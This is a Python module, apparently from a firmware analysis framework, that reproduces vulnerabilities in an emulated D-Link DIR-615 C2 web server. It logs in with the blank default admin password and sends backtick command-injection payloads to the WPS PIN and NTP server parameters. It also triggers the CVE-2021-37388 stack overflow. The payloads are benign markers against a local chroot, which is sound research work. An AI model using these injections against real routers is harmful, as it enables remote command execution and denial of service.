"""DIR-615 C2 3.03RUB21beta06 MIPS runtime scenarios learned 2026-12-25.

Uses only Mango's own ``dynamic_runner.find_runtime`` / ``ServiceSession``.
The admin password in the stock nvram.default is empty; login.cgi receives
base64(admin) and an empty password.  The two authenticated keeps are:

* sub_411B48 wps_sta_enrollee_pin -> system  (/set_sta_enrollee_pin.cgi)
* sub_411EC4 ntp_server          -> system  (/ntp_sync.cgi)

For both, a benign backtick command substitution writes a marker inside the
chroot `/tmp`; the server then exits with -11 after the response.  The marker
is the command-execution evidence (not the crash).

Run on the Linux VM as root:
    sudo python -m mango.dynamic.dir615c2_runtime --rootfs <rootfs> \
        --scenario wps_pin_command_injection
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import http.client
import json
import time
import urllib.parse
from pathlib import Path

from mango.dynamic import dynamic_runner

SCENARIOS = {
    "wps_pin_command_injection": {
        "function": "sub_411B48", "endpoint": "/set_sta_enrollee_pin.cgi",
        "param": "wps_sta_enrollee_pin", "marker": "/tmp/d615_wps_marker",
        "extra": {"html_response_page": "do_wps.asp",
                  "html_response_return_page": "do_wps.asp",
                  "wps_pin_radio": "1", "btn_connect": "Connect"},
    },
    "ntp_server_command_injection": {
        "function": "sub_411EC4", "endpoint": "/ntp_sync.cgi",
        "param": "ntp_server", "marker": "/tmp/d615_ntp_marker",
        "extra": {"html_response_page": "tools_time.asp",
                  "html_response_return_page": "tools_time.asp",
                  "ntp_period": "60"},
    },
}

CVE_SCENARIOS = {
    "cve_2021_37388_ping_ipaddr_overflow": {
        "cve": "CVE-2021-37388", "function": "get_ping_app_stat",
        "endpoint": "/ping_response.cgi", "trigger": "/tools_vct.asp",
        "param": "ping_ipaddr", "length": 201,
        "note": "POST ping_response stores ping_ipaddr globally; GET tools_vct.asp "
                "renders CmoGetStatus(ping_result) -> get_ping_app_stat -> "
                "parse_special_char (200-byte stack strcpy) -> qemu SIGSEGV",
    },
}

PROFILE = {
    "name": "D-Link DIR-615 C2 3.03RUB21beta06",
    "httpd_sha256": "2bc18062ab4555d2523c66f32237eed302655a6ebb7273051bf992e3065ec519",
}


def detect_profile(rootfs) -> dict:
    root = Path(rootfs).resolve()
    actual = hashlib.sha256((root / "sbin" / "httpd").read_bytes()).hexdigest()
    if actual != PROFILE["httpd_sha256"]:
        raise ValueError(f"unreviewed DIR-615C2 httpd SHA256: {actual}")
    return dict(PROFILE)


def _b64(value: str) -> str:
    return base64.b64encode(value.encode()).decode()


def login_form(username="admin", password="") -> str:
    """Return the form body expected after login.asp's JavaScript encoding."""
    name = _b64(username)
    return urllib.parse.urlencode({
        "html_response_page": "login.asp", "login_name": name,
        "login_pass": _b64(password), "login_n": name,
        "log_pass": _b64(password), "graph_id": "", "graph_code": "",
        "Login": " ",
    })


def marker_payload(marker: str) -> str:
    """Harmless shell command substitution: echo PWNED into a chroot path."""
    return f"`/bin/echo PWNED>{marker}`"


def _request(host: str, port: int, method: str, path: str,
             body: str | None = None, timeout=8.0):
    conn = http.client.HTTPConnection(host, port, timeout=timeout)
    try:
        headers = {}
        if body is not None:
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        conn.request(method, path, body=body, headers=headers)
        response = conn.getresponse()
        data = response.read(4000)
        return response.status, data
    finally:
        conn.close()


def _prepare_nvram(root: Path) -> None:
    """Recreate the stock files needed by httpd if a fresh rootfs lacks them."""
    for rel in ("var/run", "var/tmp", "tmp", "var/log", "var/etc", "var/misc"):
        (root / rel).mkdir(parents=True, exist_ok=True)
    source = root / "etc" / "nvram.default"
    target = root / "var" / "etc" / "nvram.conf"
    if source.is_file() and not target.exists():
        target.write_bytes(source.read_bytes())
        try:
            target.chmod(0o666)
        except OSError:
            pass


def run_scenario(rootfs, scenario: str, *, host="127.0.0.1", port=80,
                 timeout=8.0, log=print) -> dict:
    if scenario not in SCENARIOS:
        raise KeyError(scenario)
    spec = SCENARIOS[scenario]
    root = Path(rootfs).resolve()
    _prepare_nvram(root)
    runtime = dynamic_runner.find_runtime("mips", str(root), str(root / "sbin" / "httpd"))
    if not runtime:
        raise RuntimeError("Mango dynamic_runner did not find a MIPS runtime (need root/qemu-mips)")
    log(f"[dir615c2] runtime={runtime.get('label')} scenario={scenario}")
    session = dynamic_runner.ServiceSession(
        runtime, port=port, host=host,
        capture_log=f"/tmp/mango-dir615c2-{scenario}.log")
    started = session.start()
    if not started:
        raise RuntimeError(getattr(session, "error", None) or "DIR-615C2 httpd did not start")
    try:
        status, body = _request(host, port, "POST", "/login.cgi",
                                login_form(), timeout)
        logged_in = status == 200 and b"index.asp" in body
        if not logged_in:
            raise RuntimeError("admin/blank login did not return the index.asp redirect")
        marker = root / spec["marker"].lstrip("/")
        try:
            marker.unlink()
        except OSError:
            pass
        form = dict(spec["extra"])
        form[spec["param"]] = marker_payload(spec["marker"])
        status, body = _request(host, port, "POST", spec["endpoint"],
                                urllib.parse.urlencode(form), timeout)
        time.sleep(0.3)
        marker_exists = marker.is_file() and marker.read_bytes().strip() == b"PWNED"
        proc = getattr(session, "proc", None)
        exit_code = proc.poll() if proc is not None else None
        return {
            "scenario": scenario, "function": spec["function"],
            "passed": bool(marker_exists), "status": "command-execution-confirmed"
            if marker_exists else "no-hit", "http": status,
            "marker": spec["marker"], "marker_exists": marker_exists,
            "exit_code_after": exit_code,
            "evidence": "backtick substitution `/bin/echo PWNED>marker` via "
                        + spec["param"] + " -> system; marker created",
            "login": "admin/blank base64 frontend fields",
            "note": "qemu exits -11 after the response; marker is the command-exec evidence",
        }
    finally:
        session.stop()


def ping_overflow_payload(length: int = 201) -> str:
    return "A" * length


def run_cve_2021_37388(rootfs, *, host="127.0.0.1", port=80,
                        timeout=8.0, length: int = 201, log=print) -> dict:
    """Reproduce CVE-2021-37388: ping_response.cgi + tools_vct.asp two-step.

    A 100-char value stays alive; 201 chars (200-byte stack strcpy buffer plus
    NUL) makes qemu exit -11.  The follow-up GET is essential: ping_response
    only stores the value; tools_vct.asp renders ping_result and reaches
    get_ping_app_stat/parse_special_char.
    """
    root = Path(rootfs).resolve()
    _prepare_nvram(root)
    runtime = dynamic_runner.find_runtime("mips", str(root), str(root / "sbin" / "httpd"))
    if not runtime:
        raise RuntimeError("Mango dynamic_runner did not find a MIPS runtime (need root/qemu-mips)")
    log(f"[dir615c2] runtime={runtime.get('label')} cve=CVE-2021-37388 length={length}")
    session = dynamic_runner.ServiceSession(
        runtime, port=port, host=host,
        capture_log="/tmp/mango-dir615c2-cve-2021-37388.log")
    started = session.start()
    if not started:
        raise RuntimeError(getattr(session, "error", None) or "DIR-615C2 httpd did not start")
    try:
        status, body = _request(host, port, "POST", "/login.cgi",
                                login_form(), timeout)
        if status != 200 or b"index.asp" not in body:
            raise RuntimeError("admin/blank login did not return the index.asp redirect")
        form = urllib.parse.urlencode({
            "html_response_page": "tools_vct.asp",
            "html_response_return_page": "tools_vct.asp",
            "ping_ipaddr": ping_overflow_payload(length), "ping": "ping",
        })
        post_status, _ = _request(host, port, "POST", "/ping_response.cgi", form, timeout)
        get_status, _ = _request(host, port, "GET", "/tools_vct.asp", None, timeout)
        time.sleep(0.4)
        proc = getattr(session, "proc", None)
        exit_code = proc.poll() if proc is not None else None
        passed = exit_code == -11
        return {
            "scenario": "cve_2021_37388_ping_ipaddr_overflow",
            "cve": "CVE-2021-37388", "function": "get_ping_app_stat",
            "passed": passed, "status": "crash-confirmed" if passed else "no-hit",
            "http_post": post_status, "http_get": get_status,
            "payload_length": length, "exit_code_after": exit_code,
            "trigger": "POST /ping_response.cgi then GET /tools_vct.asp; "
                       "CmoGetStatus(ping_result) -> get_ping_app_stat -> "
                       "parse_special_char 200-byte strcpy",
            "login": "admin/blank base64 frontend fields",
        }
    finally:
        session.stop()


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--rootfs", required=True)
    parser.add_argument("--scenario", choices=list(SCENARIOS) + list(CVE_SCENARIOS), required=True)
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=80)
    parser.add_argument("--timeout", type=float, default=8.0)
    parser.add_argument("--length", type=int, default=201,
                        help="CVE-2021-37388 ping_ipaddr length (default 201)")
    args = parser.parse_args(argv)
    if args.scenario in CVE_SCENARIOS:
        result = run_cve_2021_37388(args.rootfs, host=args.host,
                                    port=args.port, timeout=args.timeout,
                                    length=args.length)
    else:
        result = run_scenario(args.rootfs, args.scenario, host=args.host,
                              port=args.port, timeout=args.timeout)
    print(json.dumps(result, ensure_ascii=False, indent=2))
    return 0 if result["passed"] else 1


if __name__ == "__main__":
    raise SystemExit(main())
